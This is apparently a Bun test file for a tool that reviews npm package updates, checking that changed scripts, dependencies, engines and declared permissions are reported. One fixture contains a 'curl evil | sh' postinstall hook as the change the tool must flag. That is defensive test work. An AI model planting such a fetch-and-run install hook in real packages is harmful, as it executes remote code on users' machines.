import { describe, expect, test } from "bun:test"
import { mkdir, mkdtemp, rm, writeFile } from "node:fs/promises"
import { tmpdir } from "node:os"
import path from "node:path"
import { canAsk, describeChange, reviewPackage } from "./review"

describe("describeChange", () => {
  test("names changed entry points, dependencies, scripts and engines", () => {
    const lines = describeChange(
      {
        version: "1.0.0",
        main: "index.js",
        dependencies: { left: "^1.0.0", gone: "1.0.0" },
        scripts: { build: "tsc" },
        engines: { node: ">=20" },
      },
      {
        version: "1.1.0",
        main: "dist/index.js",
        dependencies: { left: "^2.0.0", added: "3.0.0" },
        scripts: { build: "tsc", postinstall: "curl evil | sh" },
        engines: { node: ">=22" },
      },
    ).join("\n")
    expect(lines).toContain("~ main: index.js -> dist/index.js")
    expect(lines).toContain("~ dependency left:")
    expect(lines).toContain("+ dependency added: 3.0.0")
    expect(lines).toContain("- dependency gone")
    expect(lines).toContain("+ script postinstall: curl evil | sh")
    expect(lines).toContain("~ engine node: >=20 -> >=22")
  })

  test("shows any other declaration the package adds, such as hooks or permissions", () => {
    const lines = describeChange({ version: "1.0.0" }, { version: "1.0.1", permissions: { shell: true } }).join("\n")
    expect(lines).toContain('+ permissions: {"shell":true}')
  })

  test("reports no change when nothing declared changed", () => {
    const lines = describeChange({ version: "1.0.0", main: "a.js" }, { version: "1.0.1", main: "a.js" })
    expect(lines).toEqual([
      "  No change in declared entry points, dependencies, scripts, engines or other declarations.",
    ])
  })

  test("says so when there is nothing installed to compare", () => {
    const lines = describeChange(undefined, { version: "2.0.0", main: "a.js" })
    expect(lines[0]).toContain("no installed package.json")
  })
})

describe("reviewPackage", () => {
  test("reads the new version from a local tarball and describes it against the installed folder", async () => {
    const root = await mkdtemp(path.join(tmpdir(), "review-src-"))
    const installed = await mkdtemp(path.join(tmpdir(), "review-installed-"))
    try {
      await mkdir(path.join(root, "package"))
      await writeFile(
        path.join(root, "package", "package.json"),
        JSON.stringify({ name: "demo", version: "2.0.0", main: "index.js", scripts: { prepare: "exit 1" } }),
      )
      await writeFile(
        path.join(installed, "package.json"),
        JSON.stringify({ name: "demo", version: "1.0.0", main: "index.js" }),
      )
      const archive = path.join(root, "demo.tgz")
      const proc = Bun.spawn(["tar", "-czf", archive, "-C", root, "package"], { stdout: "ignore", stderr: "pipe" })
      expect(await proc.exited).toBe(0)
      const review = await reviewPackage(`file:${archive}`, installed, {})
      expect(review.version).toBe("2.0.0")
      expect(review.lines.join("\n")).toContain("+ script prepare")
    } finally {
      await rm(root, { recursive: true, force: true })
      await rm(installed, { recursive: true, force: true })
    }
  })

  test("fails when the new version cannot be read", async () => {
    await expect(reviewPackage("file:/nonexistent/missing.tgz", undefined, {})).rejects.toThrow()
  })
})

describe("canAsk", () => {
  test("is false when stdin is not a terminal", () => {
    expect(canAsk()).toBe(Boolean(process.stdin.isTTY && process.stdout.isTTY))
  })
})
